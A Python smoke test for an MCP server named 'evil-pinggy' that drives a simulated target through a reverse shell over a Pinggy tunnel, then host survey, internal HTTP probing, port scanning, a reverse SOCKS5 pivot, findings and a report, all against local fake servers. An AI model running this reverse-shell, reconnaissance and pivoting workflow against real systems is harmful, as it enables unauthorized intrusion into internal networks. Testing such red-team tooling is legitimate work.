#!/usr/bin/env python3
"""Validate survey, internal scan, SOCKS5 pivot, findings and report end to end.

Launches the packaged MCP server over stdio, catches a simulated target through Pinggy, surveys
the host, scans a local port from the target, deploys a reverse SOCKS5 pivot over a second
Pinggy tunnel and routes an echo request through it, records a finding and generates a report.

    .venv/bin/python scripts/pivot_smoke.py
"""

from __future__ import annotations

import asyncio
import contextlib
import os
import socket
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

from tests.helpers import FakeTarget


class _HtmlServer:
    def __init__(self) -> None:
        class Handler(BaseHTTPRequestHandler):
            def log_message(self, format: str, *args: object) -> None:
                return

            def do_GET(self) -> None:
                body = b"<html><head><title>Internal Portal</title></head><body>ok</body></html>"
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.server.daemon_threads = True
        self.port = self.server.server_address[1]
        self._thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self.server.shutdown()
        self.server.server_close()


def _structured(result) -> dict:
    if result.structuredContent:
        return result.structuredContent
    raise RuntimeError(f"tool returned no structured content: {result}")


class _EchoServer:
    def __init__(self) -> None:
        self._socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._socket.bind(("127.0.0.1", 0))
        self._socket.listen(4)
        self.port = self._socket.getsockname()[1]
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()

    def _serve(self) -> None:
        while True:
            try:
                conn, _ = self._socket.accept()
            except OSError:
                return
            threading.Thread(target=self._echo, args=(conn,), daemon=True).start()

    @staticmethod
    def _echo(conn: socket.socket) -> None:
        try:
            while True:
                data = conn.recv(4096)
                if not data:
                    break
                conn.sendall(data)
        except OSError:
            pass
        finally:
            conn.close()

    def stop(self) -> None:
        self._socket.close()


def _socks5_echo(socks_port: int, dest_port: int, payload: bytes) -> bytes:
    client = socket.create_connection(("127.0.0.1", socks_port), timeout=10)
    client.settimeout(10)
    try:
        client.sendall(b"\x05\x01\x00")
        assert client.recv(2) == b"\x05\x00"
        request = b"\x05\x01\x00\x01" + socket.inet_aton("127.0.0.1") + dest_port.to_bytes(2, "big")
        client.sendall(request)
        reply = client.recv(10)
        assert len(reply) == 10 and reply[0] == 5 and reply[1] == 0, reply
        client.sendall(payload)
        received = b""
        while len(received) < len(payload):
            block = client.recv(len(payload) - len(received))
            assert block, "pivot echo closed early"
            received += block
        return received
    finally:
        client.close()


async def run() -> None:
    env = os.environ.copy()
    state_dir = Path(tempfile.mkdtemp(prefix="pgx-pivot-live-"))
    env["PINGGY_MCP_STATE_DIR"] = str(state_dir)
    params = StdioServerParameters(
        command=str(ROOT / ".venv" / "bin" / "evil-pinggy"), args=[], env=env
    )
    echo = _EchoServer()
    target: FakeTarget | None = None
    async with stdio_client(params) as (read, write), ClientSession(read, write) as session:
        await session.initialize()
        started = _structured(
            await session.call_tool("reverse_shell_start", {"transport": "tcp", "wait_seconds": 30})
        )
        channel_id = started["channel_id"]
        endpoint = started["endpoint"]
        print(f"channel={channel_id} endpoint={endpoint['host']}:{endpoint['port']}")

        target = FakeTarget(str(endpoint["host"]), int(endpoint["port"]))
        pivot_id = None
        pivot_script: str | None = None
        try:
            waited = _structured(
                await session.call_tool(
                    "shell_wait", {"channel_id": channel_id, "timeout_seconds": 20}
                )
            )
            assert waited["connected"] is True, waited
            session_id = waited["session"]["session_id"]
            print(f"session={session_id}")

            survey = _structured(
                await session.call_tool("shell_survey", {"session_id": session_id})
            )
            assert "identity" in survey["sections_found"], survey["sections_found"]
            print(f"survey sections={len(survey['sections_found'])} signals={survey['signals']}")

            network = _structured(
                await session.call_tool("shell_network_info", {"session_id": session_id})
            )
            assert "interfaces" in network["sections_found"], network["sections_found"]
            print(
                f"network interfaces={len(network['interfaces'])} "
                f"suggested={network['suggested_scan_targets'][:3]}"
            )

            dns = _structured(
                await session.call_tool(
                    "shell_dns_resolve", {"session_id": session_id, "names": ["localhost"]}
                )
            )
            assert dns["resolved_count"] >= 1, dns
            print(f"dns resolved={dns['results']}")

            html = _HtmlServer()
            try:
                http_probe = _structured(
                    await session.call_tool(
                        "shell_http_probe",
                        {
                            "session_id": session_id,
                            "urls": [f"http://127.0.0.1:{html.port}/"],
                            "per_request_timeout_ms": 5000,
                        },
                    )
                )
                assert http_probe["results"][0]["status"] == 200, http_probe
                assert http_probe["results"][0]["title"] == "Internal Portal"
                print(
                    f"http_probe status={http_probe['results'][0]['status']} "
                    f"title={http_probe['results'][0]['title']!r}"
                )
            finally:
                html.stop()

            scan = _structured(
                await session.call_tool(
                    "shell_port_scan",
                    {
                        "session_id": session_id,
                        "targets": ["127.0.0.1"],
                        "ports": f"{echo.port},1",
                        "timeout_seconds": 30,
                    },
                )
            )
            found = {(item["host"], item["port"]) for item in scan["open_ports"]}
            assert ("127.0.0.1", echo.port) in found, found
            assert scan["open_ports"][0]["service"]
            print(
                f"scan open_ports={sorted(found)} hosts_up={scan['hosts_up']} "
                f"service={scan['open_ports'][0]['service']}"
            )

            opsec = _structured(await session.call_tool("opsec_check", {}))
            assert "summary" in opsec and "checks" in opsec
            print(f"opsec summary={opsec['summary']}")

            pivot = _structured(
                await session.call_tool(
                    "pivot_start",
                    {
                        "session_id": session_id,
                        "transport": "tcp",
                        "lanes": 2,
                        "deploy_wait_seconds": 20,
                        "wait_seconds": 30,
                    },
                )
            )
            pivot_id = pivot["pivot_id"]
            pivot_script = str(pivot.get("remote_script_path") or "")
            print(f"pivot={pivot_id} socks5={pivot['socks5']} deployed={pivot['deployed']}")
            socks_port = int(pivot["socks5_port"])
            payload = b"pivot-live-" * 64
            echoed = await asyncio.to_thread(_socks5_echo, socks_port, echo.port, payload)
            assert echoed == payload
            print(f"pivot echo verified ({len(echoed)} bytes)")

            status = _structured(await session.call_tool("pivot_status", {"pivot_id": pivot_id}))
            assert status["stats"]["socks_connections"] >= 1
            print(
                f"pivot stats lanes_ready={status['stats']['lanes_ready']} "
                f"bytes={status['stats']['bytes_client_to_target']}/{status['stats']['bytes_target_to_client']}"
            )
        finally:
            if target is not None:
                target.stop()
            if pivot_id:
                await session.call_tool("pivot_stop", {"pivot_id": pivot_id})
            if pivot_script:
                # simulated target runs on this host; remove the relay process/script as an operator would
                subprocess.run(["pkill", "-f", pivot_script], check=False)
                with contextlib.suppress(OSError):
                    Path(pivot_script).unlink()

        finding = _structured(
            await session.call_tool(
                "finding_add",
                {
                    "title": "Simulated pivot finding",
                    "severity": "low",
                    "target": "echo-sim",
                    "evidence": "SOCKS5 echo round trip through reverse pivot",
                },
            )
        )
        listed = await session.call_tool("finding_list", {"severity": "low"})
        raw_list = listed.structuredContent or {}
        entries = raw_list.get("result", raw_list) if isinstance(raw_list, dict) else raw_list
        assert entries and entries[0]["id"] == finding["id"], raw_list
        report = _structured(
            await session.call_tool("report_generate", {"local_path": "smoke-report.md"})
        )
        assert finding["title"] in report["markdown"]
        assert report["path"] and Path(report["path"]).is_file()
        print(f"report={report['path']} bytes={report['bytes']}")

        await session.call_tool("reverse_shell_stop", {"channel_id": channel_id})
        audit = _structured(await session.call_tool("audit_verify", {}))
        assert audit["ok"] is True and audit["entries"] > 0, audit
        print(f"audit chain ok ({audit['entries']} entries)")
        echo.stop()
        print("PASS")


if __name__ == "__main__":
    asyncio.run(run())
